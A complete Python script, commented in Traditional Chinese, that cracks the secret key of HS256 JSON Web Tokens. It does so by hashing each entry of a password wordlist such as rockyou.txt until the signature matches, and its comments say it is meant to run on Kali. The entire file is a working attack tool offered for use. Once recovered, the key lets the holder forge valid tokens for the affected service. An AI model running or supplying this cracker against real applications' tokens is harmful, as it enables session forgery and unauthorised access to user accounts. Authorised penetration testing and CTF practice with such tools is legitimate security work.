#!/usr/bin/env python3
"""
純 Python 的 JWT(HS256)金鑰字典破解 —— 只用標準函式庫,
不需要 GPU、不需 hashcat/OpenCL,VM 裡的 Kali 直接可跑。

用法:
    python3 jwtcrack.py "<完整JWT>" /usr/share/wordlists/rockyou.txt

小提醒:合法 JWT 一定以 eyJ 開頭,且分成三段 header.payload.signature。
複製時最容易漏掉開頭的 e,本腳本會主動提醒。
"""
import sys, hmac, hashlib, base64, json

def b64url_decode(s: str) -> bytes:
    return base64.urlsafe_b64decode(s + '=' * (-len(s) % 4))

def main():
    if len(sys.argv) != 3:
        print("用法: python3 jwtcrack.py <JWT> <wordlist>")
        sys.exit(1)
    token, wordlist = sys.argv[1].strip(), sys.argv[2]

    parts = token.split('.')
    if len(parts) != 3:
        print(f"[!] token 應有 3 段(header.payload.signature),你的有 {len(parts)} 段。")
        print("    請確認整段複製完整;合法 JWT 一定以 'eyJ' 開頭。")
        sys.exit(1)
    header_b64, payload_b64, sig_b64 = parts

    # 驗證 header 是否為合法 JSON(最常見錯誤:複製時漏掉開頭的 e)
    try:
        header = json.loads(b64url_decode(header_b64))
        assert isinstance(header, dict) and 'alg' in header
    except Exception:
        print("[!] header 解不開,token 很可能複製錯誤。")
        if not token.startswith('eyJ'):
            print(f"    你的 token 以 '{token[:3]}...' 開頭;合法 JWT 應以 'eyJ' 開頭。")
            print("    —— 很可能是複製時漏掉了最前面的 'e',補回去再試一次。")
        sys.exit(1)

    if header.get('alg') != 'HS256':
        print(f"[!] 這個 token 的 alg = {header.get('alg')};本腳本只破 HS256。")
        sys.exit(1)

    signing_input = (header_b64 + '.' + payload_b64).encode()
    sig_bytes = b64url_decode(sig_b64)

    with open(wordlist, 'rb') as f:
        for i, line in enumerate(f, 1):
            key = line.rstrip(b'\r\n')
            digest = hmac.new(key, signing_input, hashlib.sha256).digest()
            if hmac.compare_digest(digest, sig_bytes):
                print(f"[+] 金鑰找到(第 {i} 個):{key.decode(errors='replace')}")
                return
    print("[-] 字典跑完,沒找到金鑰(請確認 token 完整、且金鑰在字典中)")

if __name__ == '__main__':
    main()
